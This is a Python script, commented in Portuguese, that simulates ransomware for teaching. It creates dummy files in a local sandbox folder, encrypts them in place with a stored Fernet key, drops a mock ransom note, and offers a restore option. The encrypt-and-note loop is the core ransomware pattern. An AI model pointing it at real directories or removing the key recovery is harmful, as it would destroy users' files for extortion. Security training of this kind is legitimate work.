"""
AVISO LEGAL E ETICO:
Script exclusivamente educacional, executado apenas em ambiente controlado.
NAO utilize em documentos reais, outros computadores, redes ou sem autorizacao
expressa. O uso fora do escopo de estudo pode violar a lei.
"""

from pathlib import Path
from cryptography.fernet import Fernet

BASE_DIR = Path(__file__).resolve().parent / "sandbox_arquivos"
KEY_FILE = Path(__file__).resolve().parent / "chave_lab.key"
RANSOM_NOTE = BASE_DIR / "LEIA_ME_RESGATE.txt"


def preparar_arquivos_teste() -> None:
    BASE_DIR.mkdir(parents=True, exist_ok=True)
    exemplos = {
        "nota1.txt": "Arquivo ficticio 01 para simulacao de ransomware.\n",
        "financeiro_teste.txt": "Dados simulados de laboratorio.\n",
    }
    for nome, conteudo in exemplos.items():
        destino = BASE_DIR / nome
        if not destino.exists():
            destino.write_text(conteudo, encoding="utf-8")


def gerar_ou_carregar_chave() -> bytes:
    if KEY_FILE.exists():
        return KEY_FILE.read_bytes()
    chave = Fernet.generate_key()
    KEY_FILE.write_bytes(chave)
    return chave


def criptografar_sandbox() -> None:
    preparar_arquivos_teste()
    fernet = Fernet(gerar_ou_carregar_chave())

    for arquivo in BASE_DIR.iterdir():
        if arquivo.is_file() and arquivo.name != RANSOM_NOTE.name:
            arquivo.write_bytes(fernet.encrypt(arquivo.read_bytes()))

    RANSOM_NOTE.write_text(
        "SIMULACAO EDUCACIONAL: Arquivos dentro de sandbox_arquivos foram criptografados.\n"
        "Para restaurar, execute o script e escolha a opcao 2.\n",
        encoding="utf-8",
    )
    print("Sandbox criptografada com sucesso.")


def descriptografar_sandbox() -> None:
    if not KEY_FILE.exists() or not BASE_DIR.exists():
        print("Chave ou pasta de teste nao encontrada.")
        return

    fernet = Fernet(KEY_FILE.read_bytes())
    for arquivo in BASE_DIR.iterdir():
        if arquivo.is_file() and arquivo.name != RANSOM_NOTE.name:
            arquivo.write_bytes(fernet.decrypt(arquivo.read_bytes()))

    if RANSOM_NOTE.exists():
        RANSOM_NOTE.unlink()

    print("Sandbox restaurada com sucesso.")


if __name__ == "__main__":
    print("1 - Criptografar sandbox | 2 - Restaurar sandbox")
    opcao = input("Escolha: ").strip()
    if opcao == "1":
        criptografar_sandbox()
    elif opcao == "2":
        descriptografar_sandbox()
    else:
        print("Opcao invalida.")
